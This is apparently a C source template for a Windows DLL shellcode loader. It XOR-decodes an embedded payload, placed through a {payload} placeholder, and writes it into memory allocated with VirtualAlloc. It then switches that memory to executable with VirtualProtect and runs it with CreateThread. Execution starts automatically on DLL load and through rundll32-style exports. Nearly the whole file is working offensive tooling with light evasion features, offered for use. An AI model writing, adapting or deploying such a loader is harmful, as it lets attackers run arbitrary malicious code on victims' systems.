#include <stdlib.h>
#include <windows.h>
#include <stdio.h>

void decode_rolling_xor(void * buf, size_t size, unsigned char initial_key) {
    unsigned char current_key = initial_key;
    unsigned char* data = (unsigned char*)buf;
    
    for (unsigned int i = 0; i < size; i++) {
        unsigned char next_key = data[i];
        data[i] = data[i] ^ current_key ^ (unsigned char)(i & 0xFF);       
        current_key = next_key;
    }
}

void print_buffer_array(const void* buffer, size_t len) {
    if (buffer == NULL || len == 0) return;
    
    const unsigned char* data = (const unsigned char*)buffer;
    
    printf("unsigned char payload[%zu] = {\n    ", len);
    for (size_t i = 0; i < len; i++) {
        printf("0x%02X", data[i]);
        
        // Don't print a trailing comma on the very last byte
        if (i < len - 1) {
            printf(", ");
        }
        
        // Wrap lines every 12 elements to keep it clean
        if ((i + 1) % 14 == 0 && i < len - 1) {
            printf("\n    ");
        }
    }
    printf("\n};\n");
}

int run_payload(BOOL wait_for_completion) {

    if (AttachConsole(ATTACH_PARENT_PROCESS)) {
        // MinGW-compatible secure stream redirection
        freopen("CONOUT$", "w", stdout);
        freopen("CONOUT$", "w", stderr);
    }    
    OutputDebugStringA("Running shellcode...\n");
    {payload}
    decode_rolling_xor(payload, sizeof(payload), initial_key);
    SIZE_T bufsize = sizeof(payload);
    print_buffer_array(payload, sizeof(payload));
    // 1. Allocate a private memory block with Read/Write permissions
    OutputDebugStringA("Allocating memory for shellcode execution...\n");
    LPVOID exec_mem = VirtualAlloc(
        NULL, 
        bufsize, 
        MEM_COMMIT | MEM_RESERVE, 
        PAGE_READWRITE
    );

    if (exec_mem == NULL) {
        printf("Memory allocation failed. Error: %lu\n", GetLastError());
        return 1;
    }

    OutputDebugStringA("copying shellcode to allocated memory...\n");
    // 2. Copy the shellcode bytes into the allocated memory
    RtlCopyMemory(exec_mem, payload, bufsize);

    // 3. Change memory permissions to Execute (safer than creating RWX directly)
    DWORD old_protect;
    BOOL protect_success = VirtualProtect(
        exec_mem, 
        bufsize, 
        PAGE_EXECUTE_READ, 
        &old_protect
    );
    OutputDebugStringA("Changing memory protection to PAGE_EXECUTE_READ...\n");

    if (!protect_success) {
        OutputDebugStringA("Memory protection change failed.\n");
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }
    OutputDebugStringA("Creating thread for shellcode execution...\n");
    // 4. Create a thread pointing to the executable memory to run it
    HANDLE hThread = CreateThread(
        NULL, 
        0, 
        (LPTHREAD_START_ROUTINE)exec_mem, 
        NULL, 
        0, 
        NULL
    );

    if (hThread == NULL) {
        OutputDebugStringA("Thread creation failed.\n");
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }

    // 5. Wait for the shellcode execution to complete
    if (wait_for_completion) {
        OutputDebugStringA("Waiting for shellcode execution to complete...\n");
        WaitForSingleObject(hThread, INFINITE);
    }

    // Cleanup handles and memory
    OutputDebugStringA("Cleaning up handles and memory...\n");
    CloseHandle(hThread);
    // Not necessary to clean up the allocated memory
    // VirtualFree(exec_mem, 0, MEM_RELEASE);

    OutputDebugStringA("Shellcode executed successfully.\n");
    fflush(stdout); 
    return 0;    
}

BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        run_payload(FALSE);
        break;
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        break;
        case DLL_THREAD_DETACH: // A thread exits normally.
        break;
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        break;
    }
    return TRUE;
}

__declspec(dllexport) void CALLBACK run(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
{
    run_payload(TRUE);
}


__declspec(dllexport) void VoidFunc() {
    run_payload(TRUE);
}